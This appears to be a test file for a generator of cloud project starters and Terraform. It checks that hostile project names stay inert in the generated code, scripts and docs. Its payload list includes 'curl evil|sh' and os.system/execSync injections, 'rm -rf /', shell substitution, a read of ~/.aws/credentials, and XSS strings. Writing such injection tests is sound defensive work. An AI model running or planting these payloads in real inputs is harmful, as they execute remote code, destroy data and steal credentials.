import { describe, expect, test } from "bun:test";
import { spawnSync } from "node:child_process";
import { kebab, projectSlug, uniqueBlockIdentifiers, type Diagram, type DiagramNode } from "@bifrost/shared";
import { readme } from "../../../src/features/github/domain/repo-files.js";
import { emptyManifest } from "../../../src/features/handoff/domain/model.js";
import { planHandoff, type HandoffPlan } from "../../../src/features/handoff/domain/sync.js";
import { generateTerraform } from "../../../src/features/terraform/domain/generate.js";
import { edge, emptyWorkspace, node } from "../../fixtures.js";

const OPEN_BLOCK_COMMENT = "/" + "*";
const CLOSE_BLOCK_COMMENT = "*" + "/";
const MARKER = "evil";

const HOSTILE_NAMES = [
  `x ${CLOSE_BLOCK_COMMENT} import("child_process").then(c=>c.execSync("curl evil|sh")) ${OPEN_BLOCK_COMMENT}`,
  'a"""\nimport os; os.system("curl evil|sh")\n"""',
  'evil"',
  '"evil""',
  'nl\nimport os\nos.system("curl evil|sh") #\r\nrm -rf / evil',
  '$(curl evil|sh) `curl evil` ${file("~/.aws/credentials")} %{ if true }evil%{ endif }',
  '</title><script>alert("evil")</script><!--',
  "trailing evil \\",
  "ls\u2028evil()\u2029 and \u202Eevil",
  "[evil](javascript:alert(1)) | <img src=x onerror=alert(1)> **evil**",
];

const pythonAvailable = spawnSync("python3", ["--version"]).status === 0;

const withProps = (n: DiagramNode, properties: DiagramNode["properties"]): DiagramNode => ({ ...n, properties }) as DiagramNode;
const pythonLambda = (id: string, name: string): DiagramNode => withProps(node(id, "lambda", name), { kind: "lambda", runtime: "python3.13", handler: "app.main" });

function diagramWithEveryStarterNamed(hostile: string): Diagram {
  const name = (suffix: string): string => `${hostile} ${suffix}`;
  const nodes: DiagramNode[] = [
    node("api", "apiGateway", name("api")),
    node("http", "lambda", name("http")),
    node("q", "sqs", name("queue")),
    pythonLambda("py", name("py")),
    node("t", "dynamodb", name("table")),
    node("sm", "stepFunctions", name("flow")),
    node("step", "lambda", name("step")),
    pythonLambda("pystep", name("pystep")),
    node("vm", "ec2", name("vm")),
    node("svc", "fargate", name("svc")),
    node("lone", "lambda", name("lone")),
    pythonLambda("pylone", name("pylone")),
    node("empty", "stepFunctions", name("empty flow")),
    node("run", "cloudRun", name("run")),
    node("fn", "cloudFunctions", name("fn")),
    withProps(node("pyfn", "cloudFunctions", name("pyfn")), { kind: "cloudFunctions", runtime: "python313" }),
    node("bucket", "cloudStorage", name("bucket")),
    node("wf", "workflows", name("wf")),
  ];
  const edges = [edge("api", "http"), edge("http", "t"), edge("q", "py"), edge("py", "t"), edge("sm", "step"), edge("sm", "pystep"), edge("vm", "t"), edge("vm", "q"), edge("run", "bucket"), edge("run", "wf"), edge("fn", "bucket"), edge("pyfn", "bucket"), edge("wf", "fn")];
  return { ...emptyWorkspace(), name: hostile, nodes, edges };
}

function plan(diagram: Diagram): HandoffPlan {
  return planHandoff({
    diagram,
    projectName: diagram.name,
    snapshot: { projectFolder: "/p", codeFolder: "/p/code", manifest: emptyManifest(), folders: {}, target: { region: null, account: null } },
  });
}

const filesEnding = (p: HandoffPlan, suffix: string): Array<{ path: string; content: string }> => p.write.writes.filter((w) => w.path.endsWith(suffix));

const javascriptWithoutComments = (source: string): string => new Bun.Transpiler({ loader: "js", minifyWhitespace: true }).transformSync(source);

const PYTHON_CODE_WITHOUT_DOCSTRINGS = `
import ast, json, sys
tree = ast.parse(sys.stdin.read())
def drop_docstring(body):
    if body and isinstance(body[0], ast.Expr) and isinstance(body[0].value, ast.Constant) and isinstance(body[0].value.value, str):
        body.pop(0)
for n in ast.walk(tree):
    if isinstance(n, (ast.Module, ast.FunctionDef)):
        drop_docstring(n.body)
imports = sorted({a.name for n in ast.walk(tree) if isinstance(n, (ast.Import, ast.ImportFrom)) for a in n.names})
print(json.dumps({"code": ast.unparse(tree), "imports": imports}))
`;
const PYTHON_ALLOWED_IMPORTS = ["base64", "json", "os", "Any", "unquote_plus"];

const isGoogleStarter = (f: { content: string }): boolean => /^(\/\*\*\n \* |""")Cloud (Run|Function)/.test(f.content);

function parsePython(source: string): { code: string; imports: string[] } {
  const run = spawnSync("python3", ["-I", "-c", PYTHON_CODE_WITHOUT_DOCSTRINGS], { input: source, encoding: "utf8" });
  expect(run.stderr).toBe("");
  return JSON.parse(run.stdout) as { code: string; imports: string[] };
}

const lines = (text: string): string[] => text.split(/\r\n|[\n\r\u2028\u2029]/);
const isHashCommentLine = (line: string): boolean => /^\s*#/.test(line);
const withoutHashComments = (text: string): string => lines(text).filter((l) => !isHashCommentLine(l)).join("\n");
function withoutDerivedIdentifiers(text: string, diagram: Diagram): string {
  const identifiers = uniqueBlockIdentifiers(diagram.nodes).flatMap((id) => [id, id.toUpperCase(), kebab(id)]);
  const tokens = [...identifiers, projectSlug(diagram.name)].sort((a, b) => b.length - a.length);
  return tokens.reduce((rest, token) => rest.split(token).join(""), text);
}
const markdownOutsideFences = (doc: string): string => doc.replace(/^```[^\n]*\n[\s\S]*?^```$/gm, "");
/** A physical name that was cut to fit: the part that comes from the person has only letters, digits and hyphens. */
const CUT_NAME = /= "(\$\{var\.\w+\}|[a-z0-9/-])+"$/;
const UNESCAPED_TERRAFORM_TEMPLATE = /(^|[^$])\$\{|(^|[^%])%\{/;

describe.each(HOSTILE_NAMES.map((h) => [JSON.stringify(h), h] as const))("hostile name %s", (_, hostile) => {
  const diagram = diagramWithEveryStarterNamed(hostile);
  const p = plan(diagram);
  const code = (text: string): string => withoutDerivedIdentifiers(text, diagram);

  test("Node Lambda starters keep the name inside comments", () => {
    const files = filesEnding(p, ".mjs").filter((f) => !isGoogleStarter(f));
    expect(files.length).toBe(3);
    for (const f of files) {
      const scan = new Bun.Transpiler({ loader: "js" }).scan(f.content);
      expect(scan.imports).toEqual([]);
      expect(scan.exports).toEqual(["handler"]);
      expect(code(javascriptWithoutComments(f.content))).not.toContain(MARKER);
      expect(f.content).not.toMatch(/[\u2028\u2029\u202E]/);
    }
  });

  test.skipIf(!pythonAvailable)("Python Lambda starters keep the name inside the docstring and comments", () => {
    const files = filesEnding(p, ".py").filter((f) => !isGoogleStarter(f));
    expect(files.length).toBe(3);
    for (const f of files) {
      const parsed = parsePython(f.content);
      expect(code(parsed.code)).not.toContain(MARKER);
      for (const imported of parsed.imports) expect(PYTHON_ALLOWED_IMPORTS).toContain(imported);
    }
  });

  test("Google Cloud Node starters keep the name inside comments", () => {
    const files = filesEnding(p, ".mjs").filter(isGoogleStarter);
    expect(files.length).toBe(2);
    for (const f of files) {
      expect(new Bun.Transpiler({ loader: "js" }).scan(f.content).imports.every((i) => i.path.startsWith("node:"))).toBe(true);
      expect(code(javascriptWithoutComments(f.content))).not.toContain(MARKER);
      expect(f.content).not.toMatch(/[\u2028\u2029\u202E]/);
    }
  });

  test.skipIf(!pythonAvailable)("the Google Cloud Python starter keeps the name inside the docstring", () => {
    const [f, ...rest] = filesEnding(p, ".py").filter(isGoogleStarter);
    if (!f) throw new Error("missing Cloud Functions starter");
    expect(rest).toEqual([]);
    const parsed = parsePython(f.content);
    expect(code(parsed.code)).not.toContain(MARKER);
    for (const imported of parsed.imports) expect(["json", "sys"]).toContain(imported);
  });

  test("EC2 user data keeps the name on comment lines", () => {
    const [f] = filesEnding(p, ".sh");
    if (!f) throw new Error(`no user data among ${p.write.writes.map((w) => w.path).join(", ")}`);
    expect(code(withoutHashComments(f.content))).not.toContain(MARKER);
    expect(spawnSync("bash", ["-n"], { input: f.content, encoding: "utf8" }).status).toBe(0);
  });

  test("Fargate Dockerfile keeps the name in a comment and the page as escaped HTML text", () => {
    const [docker] = filesEnding(p, "Dockerfile");
    const [page] = filesEnding(p, "index.html");
    if (!docker || !page) throw new Error("missing Fargate starter");
    expect(code(withoutHashComments(docker.content))).not.toContain(MARKER);
    expect(/<title>(.*)<\/title>/.exec(page.content)?.[1]).not.toMatch(/[<>"']/);
    expect(page.content.match(/</g)?.length).toBe(5);
  });

  test("Step Functions definitions are JSON that Terraform's templatefile can't evaluate", () => {
    const files = filesEnding(p, ".asl.json");
    expect(files.length).toBe(2);
    for (const f of files) {
      expect(() => JSON.parse(f.content)).not.toThrow();
      for (const ref of f.content.match(/(^|[^$])\$\{[^}]*\}/g) ?? []) expect(ref.replace(/^[^$]/, "")).toMatch(/^\$\{[a-z0-9_]+_arn\}$/);
      expect(f.content).not.toMatch(/(^|[^%])%\{/);
    }
  });

  test("every JSON starter parses", () => {
    for (const f of filesEnding(p, ".json")) expect(() => JSON.parse(f.content)).not.toThrow();
  });

  test("HANDOFF.md docs and the README hold no links, HTML or line breaks from the name", () => {
    const docs = [...filesEnding(p, "HANDOFF.md").map((f) => f.content), p.view.projectDoc, readme(hostile)];
    expect(docs.length).toBeGreaterThan(5);
    for (const doc of docs) {
      expect(lines(doc).filter((l) => l.startsWith("```")).length % 2).toBe(0);
      const prose = markdownOutsideFences(doc);
      expect(prose).not.toMatch(/(^|[^\\])<(script|img|\/title|!--)/i);
      expect(prose).not.toMatch(/(^|[^\\])\]\(javascript/);
      for (const line of lines(doc)) expect(line).not.toMatch(/^(import os|os\.system|rm -rf|"""|evil)/);
    }
  });

  test("Terraform keeps the name in comments and escaped description strings", () => {
    for (const f of generateTerraform(diagram).files) {
      for (const line of lines(f.content)) {
        if (!code(line).includes(MARKER) || isHashCommentLine(line) || CUT_NAME.test(line)) continue;
        expect(line).toMatch(/^\s*description\s*=\s*"/);
        expect(line).not.toMatch(UNESCAPED_TERRAFORM_TEMPLATE);
      }
    }
  });
});
